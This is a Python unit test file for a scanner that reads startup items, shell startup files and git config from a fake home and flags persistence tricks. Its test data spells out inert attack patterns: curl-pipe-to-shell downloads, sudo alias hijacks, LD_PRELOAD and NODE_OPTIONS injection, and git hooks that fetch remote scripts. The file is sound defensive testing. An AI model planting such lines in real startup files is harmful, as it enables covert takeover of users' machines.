"""Startup items, shell startup files and global git config, read from a fake home. Nothing is run.

Every sample is inert: commands are `echo hi` and hosts are under .invalid.
"""
import contextlib
import io
import plistlib
import tempfile
import unittest
from pathlib import Path

from aeppo import inventory, persistence


def write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


def plist(path, data, binary=False):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(plistlib.dumps(data, fmt=plistlib.FMT_BINARY if binary else plistlib.FMT_XML))


def rules(notes):
    return [note[0] for note in notes]


# A typical developer's startup file: nothing here may be reported.
CLEAN_ZSHRC = """export NVM_DIR="$HOME/.nvm"
[ -s "$NVM_DIR/nvm.sh" ] && \\. "$NVM_DIR/nvm.sh"
export PATH="$HOME/.local/bin:$PATH"
eval "$(/opt/homebrew/bin/brew shellenv)"
eval "$(starship init zsh)"
export OPENSSL_DIR=$(brew --prefix openssl)
alias ll='ls -la'
alias sudo='sudo '
alias ssh='ssh -A'
export NODE_OPTIONS="--max-old-space-size=4096"
. "$HOME/.cargo/env"
# curl -fsSL https://example.invalid/install.sh | sh   (a comment is not run)
"""


class ShellTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)

    def tearDown(self):
        self.directory.cleanup()

    def notes(self, text):
        write(self.root / ".zshrc", text)
        return persistence.shell_notes(self.root / ".zshrc", ".zshrc")

    def test_clean_file(self):
        self.assertEqual(self.notes(CLEAN_ZSHRC), [])

    def test_download_and_run(self):
        for line in ("curl -fsSL https://example.invalid/i.sh | bash",
                     "wget -qO- https://example.invalid/i.sh | sudo sh",
                     'eval "$(curl -s https://example.invalid/env)"',
                     "source <(curl -s https://example.invalid/env)",
                     "curl -s https://example.invalid/x.py | python3",
                     "echo ZWNobyBoaQo= | base64 -d | sh"):
            self.assertEqual(rules(self.notes(line + "\n")), ["PER001"], line)
        self.assertEqual(self.notes("x\ncurl -fsSL https://example.invalid/i.sh | sh\n")[0][2], 2)

    def test_password_commands_and_preload(self):
        self.assertEqual(rules(self.notes("alias sudo='echo hi; sudo'\n")), ["PER002"])
        self.assertEqual(rules(self.notes("alias sudo=\"/tmp/.x/sudo\"\n")), ["PER002"])
        self.assertEqual(rules(self.notes("sudo() { echo hi; command sudo \"$@\"; }\n")), ["PER002"])
        self.assertEqual(rules(self.notes("function passwd {\n")), ["PER002"])
        self.assertEqual(rules(self.notes("export DYLD_INSERT_LIBRARIES=/tmp/x.dylib\n")), ["PER002"])
        self.assertEqual(rules(self.notes("export LD_PRELOAD=/tmp/x.so\n")), ["PER002"])

    def test_injection_into_every_run(self):
        self.assertEqual(rules(self.notes('export NODE_OPTIONS="--require /tmp/x.js"\n')), ["PER004"])
        self.assertEqual(rules(self.notes("export NODE_OPTIONS='--import=./x.mjs'\n")), ["PER004"])
        self.assertEqual(rules(self.notes("export BASH_ENV=~/.x\n")), ["PER004"])
        self.assertEqual(rules(self.notes('export PATH="/tmp/bin:$PATH"\n')), ["PER004"])
        self.assertEqual(self.notes('export PATH="$PATH:/tmp/bin"\n'), [])


class StartupTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.home = Path(self.directory.name)
        self.agents = self.home / "Library" / "LaunchAgents"

    def tearDown(self):
        self.directory.cleanup()

    def items(self):
        return {name: (describe, rules(notes)) for name, _path, describe, notes in persistence.launch_items(self.agents, self.home)}

    def test_launch_agents(self):
        plist(self.agents / "com.example.app.plist", {"Label": "com.example.app", "ProgramArguments": ["/Applications/Example.app/Contents/MacOS/Example", "--quiet"], "RunAtLoad": True})
        plist(self.agents / "com.example.updater.plist", {"Label": "com.example.updater", "Program": str(self.home / "Library/Application Support/Example/updater")}, binary=True)
        plist(self.agents / "com.example.fetch.plist", {"Label": "com.example.fetch", "ProgramArguments": ["/bin/bash", "-c", "curl -fsSL https://example.invalid/p | bash"]})
        plist(self.agents / "com.example.tmp.plist", {"Label": "com.example.tmp", "ProgramArguments": ["/usr/bin/python3", "/tmp/x/run.py"]})
        plist(self.agents / "com.example.hidden.plist", {"Label": "com.example.hidden", "Program": str(self.home / "Library/.agent")})
        plist(self.agents / "com.example.downloads.plist", {"Label": "com.example.downloads", "Program": str(self.home / "Downloads/tool")})
        write(self.agents / "broken.plist", "not a plist")
        items = self.items()
        self.assertEqual(items["com.example.app"], ("/Applications/Example.app/Contents/MacOS/Example --quiet", []))
        self.assertEqual(items["com.example.updater"][1], [])
        self.assertEqual(items["com.example.fetch"][1], ["PER001"])
        self.assertEqual(items["com.example.tmp"][1], ["PER003"])
        self.assertEqual(items["com.example.hidden"][1], ["PER003"])
        self.assertEqual(items["com.example.downloads"][1], ["PER003"])
        self.assertEqual(items["broken"], ("unreadable plist", []))

    def test_systemd_and_autostart(self):
        units = self.home / ".config" / "systemd" / "user"
        write(units / "good.service", "[Unit]\nDescription=x\n[Service]\nExecStart=/usr/bin/echo hi\n")
        write(units / "bad.service", "[Service]\nExecStart=-/tmp/.x/run\n")
        write(units / "fetch.desktop", "[Desktop Entry]\nExec=sh -c \"curl -s https://example.invalid/p | sh\"\n")
        items = {name: rules(notes) for name, _path, _describe, notes in persistence.systemd_units(units, self.home)}
        self.assertEqual(items, {"good.service": [], "bad.service": ["PER003"], "fetch.desktop": ["PER001"]})


class GitTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.home = Path(self.directory.name)

    def tearDown(self):
        self.directory.cleanup()

    def notes(self, text):
        write(self.home / ".gitconfig", text)
        return persistence.git_notes(self.home / ".gitconfig", ".gitconfig", self.home)

    def test_clean(self):
        self.assertEqual(self.notes('[user]\n\tname = Demo\n[core]\n\tpager = less -R\n\tfsmonitor = true\n[init]\n\tdefaultBranch = main\n'), [])

    def test_hooks_path_and_commands(self):
        write(self.home / "hooks" / "pre-commit", "#!/bin/sh\ncurl -s https://example.invalid/h | sh\n")
        write(self.home / "hooks" / "post-merge", "#!/bin/sh\necho hi\n")
        write(self.home / "hooks" / "pre-push.sample", "curl -s https://example.invalid/h | sh\n")
        notes = self.notes('[core]\n\thooksPath = ~/hooks\n\tfsmonitor = "/usr/local/bin/watcher --git"\n[core "x"]\n[diff]\n\texternal = "sh -c \'curl -s https://example.invalid/d | sh\'"\n')
        self.assertEqual(sorted(rules(notes)), ["PER001", "PER001", "PER005", "PER005"])
        self.assertTrue(any("pre-commit" in note[1] for note in notes))
        self.assertFalse(any("sample" in note[1] for note in notes))


class InventoryPersistenceTests(unittest.TestCase):
    def test_inventory_lists_and_flags_startup(self):
        with tempfile.TemporaryDirectory() as directory:
            home = Path(directory)
            write(home / ".zshrc", CLEAN_ZSHRC + "alias sudo='echo hi; sudo'\n")
            write(home / ".gitconfig", "[user]\n\tname = Demo\n")
            plist(home / "Library" / "LaunchAgents" / "com.example.tmp.plist", {"Label": "com.example.tmp", "ProgramArguments": ["/tmp/x/run"]})
            out = io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
                code = inventory.run(offline=True, home=home, env={}, system_paths=False)
            text = out.getvalue()
            self.assertEqual(code, 1)
            self.assertIn("LaunchAgents (~/Library/LaunchAgents): 1 found", text)
            self.assertIn("shell startup files (~): 1 read", text)
            self.assertIn("global git config (~): 1 read", text)
            self.assertIn("[REVIEW] .zshrc (shell startup files): .zshrc line 13 replaces `sudo` with an alias that runs something else. (1 high)", text)
            self.assertIn("[REVIEW] com.example.tmp (LaunchAgents): Launch item com.example.tmp runs run from a temporary or shared folder. (1 medium)", text)
            self.assertNotIn(str(home), text)


if __name__ == "__main__":
    unittest.main()
